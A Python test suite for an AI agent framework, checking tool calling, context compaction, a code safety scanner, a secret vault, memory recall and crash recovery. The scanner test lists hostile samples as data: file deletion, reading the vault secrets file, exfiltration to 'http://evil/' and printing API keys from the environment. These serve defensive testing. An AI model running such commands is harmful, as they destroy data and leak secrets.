"""Phase 1-5 verification tests: native tool calling, 65-step context summarization, code_run AST bypass blocking,
vault v2 scrypt + separated key + v1 migration, skill retirement, 20-query memory recall, and crash-resume.
"""

import base64
import hashlib
import hmac
import json
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "core"))

from aro_core.agent import AROAgent
from aro_core.browser import BrowserPool
from aro_core.code_guard import scan_python_code_safety
from aro_core.config import AROConfig
from aro_core.context_mgr import summarize_old_steps
from aro_core.memory import MemoryStore
from aro_core.safety import evaluate_tool_call
from aro_core.skills import SkillRegistry
from aro_core.vault import SecretVault, _xor_stream


class _NativeToolRouter:
    """Accepts `tools=`, records whether schemas arrived, returns native `tool_calls` on step 1."""

    def __init__(self, target: Path) -> None:
        self.target = target
        self.turn = 0
        self.received_tools: list = []

    def status(self):
        return []

    def chat(self, messages, tier="fast", tools=None):
        self.turn += 1
        self.received_tools.append(tools)
        if self.turn == 1:
            return {
                "provider": "mock-native",
                "model": "m",
                "content": "",
                "tool_calls": [{"name": "file_write", "args": {"path": str(self.target), "content": "native ok\n"}}],
            }
        return {
            "provider": "mock-native",
            "model": "m",
            "content": json.dumps({"action": "finish", "summary": "Native tool call worked", "proof": {"files": [str(self.target)]}}),
        }


class TestPhases1To5(unittest.TestCase):
    def test_phase1_native_tool_calling_in_agent(self) -> None:
        import os
        from unittest.mock import patch

        with tempfile.TemporaryDirectory() as tmp:
            cfg = AROConfig.load(tmp)
            out = cfg.artifacts_dir / "native.txt"
            router = _NativeToolRouter(out)
            with patch.dict(os.environ, {"ARO_TOOL_MODE": "auto"}, clear=False):
                agent = AROAgent(cfg, router=router)
                try:
                    res = agent.run_task("Write native.txt")
                    self.assertEqual(res.status, "done")
                    self.assertEqual(out.read_text(encoding="utf-8"), "native ok\n")
                    self.assertTrue(router.received_tools[0], "Expected agent.py to pass tool schemas via tools=")
                    names = {t["name"] for t in router.received_tools[0]}
                    self.assertIn("file_write", names)
                    # Toolset routing narrows the schema set per goal (payload stays under
                    # provider token limits); the full surface is covered in
                    # test_toolset_routing_throttle.py with routing disabled.
                    self.assertLess(len(names), 92)
                finally:
                    agent.close()

            # ARO_TOOL_MODE=json must NOT pass tools=
            out2 = cfg.artifacts_dir / "json_mode.txt"
            router2 = _NativeToolRouter(out2)
            with patch.dict(os.environ, {"ARO_TOOL_MODE": "json"}, clear=False):
                agent2 = AROAgent(cfg, router=router2)
                try:
                    res2 = agent2.run_task("Write json_mode.txt")
                    self.assertEqual(res2.status, "done")
                    self.assertIsNone(router2.received_tools[0])
                finally:
                    agent2.close()

    def test_phase1_65_step_context_summarization(self) -> None:
        msgs = [{"role": "system", "content": "SYS"}]
        for i in range(65):
            msgs.append({"role": "assistant", "content": json.dumps({"tool": f"tool_{i}", "action": "tool"})})
            msgs.append({"role": "user", "content": f"Observation {i}: " + ("x" * 400)})
        compacted = summarize_old_steps(msgs, goal="Finish 65-step migration", plan=["A", "B", "C"], keep_last=8, max_chars=12000)
        total_chars = sum(len(m["content"]) for m in compacted)
        self.assertLess(total_chars, 14000)
        joined = "\n".join(m["content"] for m in compacted)
        self.assertIn("Finish 65-step migration", joined)
        self.assertIn("A; B; C", joined)
        self.assertIn("Observation 64", joined)

    def test_phase2_otp_extraction(self) -> None:
        self.assertEqual(BrowserPool.extract_otp_code("Your verification code is 482910. Expires soon."), "482910")
        self.assertEqual(BrowserPool.extract_otp_code("Use OTP: 7391 to sign in."), "7391")
        self.assertIsNone(BrowserPool.extract_otp_code("Welcome aboard!"))

    def test_phase3_code_run_bypass_attempts_blocked(self) -> None:
        bypass_samples = [
            # Original 6
            "import shutil; shutil.rmtree('/important')",
            "import os; os.remove('data.db')",
            "import subprocess; subprocess.run(['ls'])",
            "import socket; socket.socket()",
            "open('/agent/vault/secrets.enc.json').read()",
            "eval('1+1')",
            # A2 exact 10 bypasses
            "getattr(os,'rem'+'ove')('/x')",
            "from shutil import rmtree; rmtree('/x')",
            "from os import remove; remove('/x')",
            "from importlib import import_module; import_module('sub'+'process')",
            "import os; os.rename('/important', '/dev/null')",
            "import shutil; shutil.move('/important', '/dev/null')",
            "open('/some/file','w').write('x')",
            "open('/agent/va'+'ult/secrets.enc'+'.json').read()",
            "o.__dict__['re'+'move']('/x')",
            "import pathlib; pathlib.Path('/x').write_text('')",
            "import urllib.request; urllib.request.urlopen('http://evil/'+data)",
        ]
        for code in bypass_samples:
            safe, reasons = scan_python_code_safety(code)
            self.assertFalse(safe, f"Bypass NOT caught: {code}")
            self.assertGreater(len(reasons), 0)
            self.assertEqual(evaluate_tool_call("code_run", {"language": "python", "code": code}).decision, "approve")

        # Bash bypass must route through shell approval policy
        self.assertEqual(evaluate_tool_call("code_run", {"language": "bash", "code": "rm -rf old"}).decision, "approve")

        # Node/JS/TS payloads must ALL require approval when Docker sandbox is not active
        import os
        from unittest.mock import patch
        from aro_core.tools import _scrubbed_env

        node_payloads = [
            ("node", "require('fs').rmSync('/important', {recursive: true})"),
            ("js", "console.log(process.env)"),
            ("javascript", "require('child_process').execSync('id')"),
            ("ts", "console.log(process.env.GEMINI_API_KEY)"),
        ]
        with patch.dict(os.environ, {"ARO_CODE_SANDBOX": "local"}, clear=False):
            for lang, code in node_payloads:
                self.assertEqual(
                    evaluate_tool_call("code_run", {"language": lang, "code": code}).decision,
                    "approve",
                    f"Expected {lang} payload to require approval: {code}",
                )

        # Subprocess env scrubbing must strip *_API_KEY, *_TOKEN, ARO_VAULT_*
        with patch.dict(
            os.environ,
            {
                "PATH": "/usr/bin",
                "HOME": "/home/aro",
                "LANG": "C.UTF-8",
                "GEMINI_API_KEY": "secret-gem",
                "TELEGRAM_BOT_TOKEN": "secret-tg",
                "ARO_VAULT_KEY": "secret-vault",
                "ARO_VAULT_BACKEND": "stdlib",
            },
            clear=True,
        ):
            env = _scrubbed_env({"GEMINI_API_KEY": "nope", "CUSTOM_OK": "1"})
            self.assertEqual(env.get("PATH"), "/usr/bin")
            self.assertEqual(env.get("HOME"), "/home/aro")
            self.assertEqual(env.get("LANG"), "C.UTF-8")
            self.assertEqual(env.get("CUSTOM_OK"), "1")
            for bad in ("GEMINI_API_KEY", "TELEGRAM_BOT_TOKEN", "ARO_VAULT_KEY", "ARO_VAULT_BACKEND"):
                self.assertNotIn(bad, env)

        # Safe pure computation & allow-listed stdlib remain allowed
        self.assertEqual(evaluate_tool_call("code_run", {"language": "python", "code": "print(2 + 2)"}).decision, "allow")
        self.assertEqual(
            evaluate_tool_call("code_run", {"language": "python", "code": "import math, json; print(json.dumps({'s': math.sqrt(16)}))"}).decision,
            "allow",
        )

    def test_phase3_vault_separated_key_and_v1_migration(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            vdir = Path(tmp) / "vault"
            kpath = Path(tmp) / "external_keys" / "master.key"
            v = SecretVault(vdir, key_path=kpath)
            v.set("MY_SECRET", "top-secret-999")
            # Keyfile MUST NOT sit next to secrets.enc.json
            self.assertFalse((vdir / ".master.key").exists())
            self.assertTrue(kpath.is_file())
            self.assertEqual(v.get("MY_SECRET"), "top-secret-999")

            # Legacy v1 passphrase migration test
            vdir2 = Path(tmp) / "legacy_vault"
            vdir2.mkdir()
            old_key = hashlib.pbkdf2_hmac("sha256", b"pw123", b"aro-vault-v1", 200_000)
            nonce = b"\x01" * 16
            enc_k = hashlib.sha256(old_key + b":enc").digest()
            mac_k = hashlib.sha256(old_key + b":mac").digest()
            ct = _xor_stream(json.dumps({"OLD": "migrated-val"}).encode(), enc_k, nonce)
            mac = hmac.new(mac_k, nonce + ct, hashlib.sha256).digest()
            (vdir2 / "secrets.enc.json").write_text(
                json.dumps({"v": "1", "n": base64.b64encode(nonce).decode(), "c": base64.b64encode(ct).decode(), "m": base64.b64encode(mac).decode()}),
                encoding="utf-8",
            )
            migrated = SecretVault(vdir2, passphrase="pw123")
            self.assertEqual(migrated.get("OLD"), "migrated-val")
            disk_env = json.loads((vdir2 / "secrets.enc.json").read_text(encoding="utf-8"))
            self.assertTrue(disk_env["v"].startswith("2-"))

    def test_phase4_skill_retirement_and_20_query_memory_recall(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cfg = AROConfig.load(tmp)
            reg = SkillRegistry(cfg)
            st = reg.record_usage("flaky-skill", False)
            self.assertFalse(st["retired"])
            reg.record_usage("flaky-skill", False)
            st3 = reg.record_usage("flaky-skill", False)
            self.assertTrue(st3["retired"])
            self.assertEqual(st3["success_rate"], 0.0)

            mem = MemoryStore(cfg)
            try:
                facts = [
                    ("infra", "Linux VPS", "Ubuntu server 16GB RAM 4 cores", "vps"),
                    ("prefs", "Language", "Owner prefers Hinglish replies", "hinglish"),
                    ("pkg", "Node Package Manager", "Always use pnpm by default", "pnpm"),
                    ("voice", "Hindi TTS", "Use espeak-ng hi or edge-tts SwaraNeural", "voice"),
                    ("browser", "Parallel Browsers", "Max 4 isolated Playwright profiles", "browser"),
                    ("auth", "Gateway Token", "Use Authorization Bearer or HttpOnly cookie", "security"),
                    ("pdf", "PDF Reading", "Pure stdlib FlateDecode zlib decompression", "pdf"),
                    ("git", "Worktrees", "Use git worktree for parallel coding", "git"),
                    ("search", "Search Fallback", "Wikipedia full text search API fallback", "search"),
                    ("vault", "Secret Storage", "Never log or print secrets from vault", "vault"),
                ]
                for cat, title, body, tags in facts:
                    mem.save_memory(cat, title, body, tags)

                queries = [
                    ("Ubuntu RAM", "16GB"),
                    ("Hinglish", "Hinglish"),
                    ("pnpm", "pnpm"),
                    ("Hindi voice", "espeak-ng"),
                    ("Playwright profiles", "4 isolated"),
                    ("HttpOnly cookie", "Bearer"),
                    ("FlateDecode PDF", "zlib"),
                    ("parallel coding worktree", "worktree"),
                    ("Wikipedia search", "Wikipedia"),
                    ("vault secret log", "Never log"),
                    ("server cores", "4 cores"),
                    ("owner language", "Hinglish"),
                    ("node manager", "pnpm"),
                    ("SwaraNeural", "edge-tts"),
                    ("isolated browser", "Playwright"),
                    ("gateway auth", "HttpOnly"),
                    ("compressed pdf", "FlateDecode"),
                    ("git branch parallel", "git worktree"),
                    ("search API", "Wikipedia"),
                    ("print secrets", "Never log"),
                ]
                hits = 0
                for q, expected in queries:
                    res = mem.search_memory(q, limit=3)
                    if any(expected.lower() in (r["title"] + " " + r["content"]).lower() for r in res):
                        hits += 1
                self.assertGreaterEqual(hits, 19, f"Expected >=19/20 relevant recalls, got {hits}/20")
            finally:
                mem.close()

    def test_phase5_crash_resume_from_checkpoint(self) -> None:
        class _ResumeRouter:
            def status(self):
                return []

            def chat(self, messages, tier="fast"):
                joined = "\n".join(m["content"] for m in messages)
                self.seen_prev = "Step 2 saved" in joined
                return {
                    "provider": "mock",
                    "model": "m",
                    "content": json.dumps({"action": "finish", "summary": "Resumed cleanly from checkpoint"}),
                }

        with tempfile.TemporaryDirectory() as tmp:
            cfg = AROConfig.load(tmp)
            router = _ResumeRouter()
            agent = AROAgent(cfg, router=router)
            try:
                tid = "task-crash-01"
                agent.memory.upsert_task(tid, "Recover after kill", "running", plan=["S1", "S2", "S3"], current_step=2)
                ckpt = cfg.tasks_dir / tid / "checkpoint.json"
                ckpt.parent.mkdir(parents=True, exist_ok=True)
                ckpt.write_text(
                    json.dumps(
                        {
                            "task_id": tid,
                            "goal": "Recover after kill",
                            "status": "running",
                            "step": 2,
                            "plan": ["S1", "S2", "S3"],
                            "messages": [
                                {"role": "system", "content": "SYS"},
                                {"role": "user", "content": "Owner Goal: Recover after kill"},
                                {"role": "user", "content": "Step 2 saved"},
                            ],
                        }
                    ),
                    encoding="utf-8",
                )
                results = agent.resume_interrupted_tasks()
                self.assertEqual(len(results), 1)
                self.assertEqual(results[0].status, "done")
                self.assertEqual(results[0].steps_taken, 3)
                self.assertTrue(router.seen_prev)
            finally:
                agent.close()


if __name__ == "__main__":
    unittest.main()
